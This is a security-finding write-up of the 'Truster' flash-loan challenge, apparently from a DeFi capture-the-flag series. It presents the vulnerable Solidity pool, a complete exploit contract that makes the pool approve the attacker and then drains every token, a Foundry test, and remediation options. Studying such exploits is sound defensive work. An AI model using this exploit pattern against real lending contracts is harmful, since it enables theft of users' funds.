# Security Finding: Truster – Unauthorized Token Withdrawal Through Arbitrary External Calls

## 1. Summary

The `TrusterLenderPool` contract contains a vulnerability in its `flashLoan()` function that allows an attacker to withdraw all the tokens held by the pool without taking out an actual loan.

The vulnerability exists because the pool allows the caller to specify an arbitrary target contract and calldata to execute during a flash loan.

An attacker can exploit this functionality by making the pool call the token contract and approve the attacker's exploit contract to spend the pool's entire token balance.
The attacker can then use this approval to transfer all the tokens from the pool to a recovery address.

The attack does not require borrowing any tokens. A flash loan amount of zero is sufficient to execute the malicious approval.

## 2. Severity

**Critical – Unauthorized Withdrawal of Pool Funds**

The vulnerability can be exploited by any unprivileged user without requiring ownership or special permissions.

An attacker can drain the entire token balance held by the pool through a single transaction.

## 3. Affected Contract

**Contract:** `TrusterLenderPool.sol`

**Affected function:** `flashLoan()`

Vulnerable code:

```solidity
function flashLoan(
    uint256 amount,
    address borrower,
    address target,
    bytes calldata data
)
    external
    nonReentrant
    returns (bool)
{
    uint256 balanceBefore = token.balanceOf(address(this));

    token.transfer(borrower, amount);
    target.functionCall(data);

    if (token.balanceOf(address(this)) < balanceBefore) {
        revert RepayFailed();
    }

    return true;
}
```

The main issue is this line:

```solidity
target.functionCall(data);
```

The caller can choose which contract the pool interacts with and what function it executes.

There is no restriction preventing the caller from choosing the token contract as the target and executing an approval on behalf of the pool.

## 4. Root Cause Analysis

The root cause is the pool's ability to execute arbitrary external calls using its own address.

When the pool calls the token contract, the token sees the pool as the caller (`msg.sender`).

This means an attacker can instruct the pool to execute:

```solidity
token.approve(attacker, type(uint256).max);
```

As a result, the pool grants the attacker's contract unlimited permission to transfer its tokens.

The pool's repayment check does not prevent this attack because it only checks the pool's token balance.

Approving another contract to spend tokens does not immediately reduce the pool's balance. Therefore, the balance check succeeds even though the attacker has obtained permission to withdraw all the funds.

## 5. Attack Scenario

An attacker can exploit this vulnerability through the following steps:

### Step 1: Deploy an exploit contract

The attacker deploys a contract that interacts with the vulnerable pool and token.

### Step 2: Prepare a malicious approval call

The attacker encodes an `approve()` call that gives the exploit contract unlimited allowance over the pool's tokens.

```solidity
bytes memory data = abi.encodeWithSignature(
    "approve(address,uint256)",
    address(this),
    type(uint256).max
);
```

### Step 3: Request a zero-value flash loan

The exploit contract calls the pool's `flashLoan()` function:

```solidity
pool.flashLoan(
    0,
    address(this),
    address(token),
    data
);
```

Although the loan amount is zero, the pool still executes the supplied external call.

### Step 4: The pool approves the attacker

The pool calls the token contract and executes the encoded approval.

Because the pool is making this call, the token records the pool as the owner of the tokens and the exploit contract as the spender.

The exploit contract now has permission to transfer the pool's entire token balance.

### Step 5: Withdraw all pool tokens

The exploit contract calls:

```solidity
token.transferFrom(
    address(pool),
    recovery,
    token.balanceOf(address(pool))
);
```

This transfers the entire token balance from the pool to the recovery address.

The attack succeeds because the approval was granted during the flash loan, while the actual token withdrawal happens after the flash loan has completed.

## 6. Impact

The vulnerability allows an attacker to drain all tokens held by the lending pool.

The consequences include:

- Complete loss of the pool's token reserves.
- Unauthorized withdrawal without borrowing or repaying tokens.
- No requirement for privileged access.
- The attacker can execute the exploit in a single transaction.

In the challenge setup, the pool initially holds 1,000,000 DVT tokens. The exploit transfers the entire balance to the recovery address.

## 7. Proof of Concept

The vulnerability can be demonstrated with the following exploit contract:

```solidity
contract TrusterExploit {
    function attack(
        address _pool,
        address _token,
        address _recovery
    ) external {
        TrusterLenderPool pool = TrusterLenderPool(_pool);
        IERC20 token = IERC20(_token);

        // Encode approval for the exploit contract
        bytes memory data = abi.encodeWithSignature(
            "approve(address,uint256)",
            address(this),
            type(uint256).max
        );

        // Request a zero-value flash loan
        pool.flashLoan(
            0,
            address(this),
            _token,
            data
        );

        // Transfer the entire pool balance to recovery
        token.transferFrom(
            _pool,
            _recovery,
            token.balanceOf(_pool)
        );
    }
}
```

The corresponding test calls the exploit contract:

```solidity
function test_truster() public {
    // Deploy exploit before impersonating the player
    TrusterExploit exploit = new TrusterExploit();

    vm.startPrank(player, player);

    exploit.attack(
        address(pool),
        address(token),
        recovery
    );

    vm.stopPrank();

    _isSolved();
}
```

The test demonstrates that:

- The exploit successfully obtains an allowance from the pool.
- The pool's entire token balance is transferred to recovery.
- The player executes the attack in a single transaction.

**Expected final balances:**

| Account | DVT Balance |
|---|---:|
| Pool | 0 DVT |
| Recovery | 1,000,000 DVT |

## 8. Recommended Remediation

The contract should not allow unrestricted external calls using the pool's authority.

Possible remediation approaches include:

### Option 1: Restrict external call targets

The pool should not allow arbitrary target addresses. External calls should be limited to explicitly trusted contracts and necessary operations.

### Option 2: Remove arbitrary calldata execution

Instead of accepting arbitrary calldata from the caller, the pool should implement the required flash loan functionality directly and control which operations can be performed.

### Option 3: Prevent unauthorized token approvals

The pool should never grant token spending permissions based on arbitrary user-supplied calldata.

Where approvals are necessary, they should be restricted to trusted spenders and appropriate amounts.

## 9. Conclusion

The Truster vulnerability demonstrates how allowing arbitrary external calls can give attackers control over a contract's own permissions and assets.

Although the pool checks that its token balance has not decreased during the flash loan, this check does not account for malicious approvals that allow tokens to be withdrawn later.

The attacker does not need to borrow any tokens. By requesting a zero-value flash loan and making the pool approve the exploit contract, the attacker can drain the entire pool.

**Key Security Lesson:** Smart contracts should never execute arbitrary external calls using their own authority without strict validation. An approval can be just as dangerous as an immediate transfer because it gives another contract permission to move funds.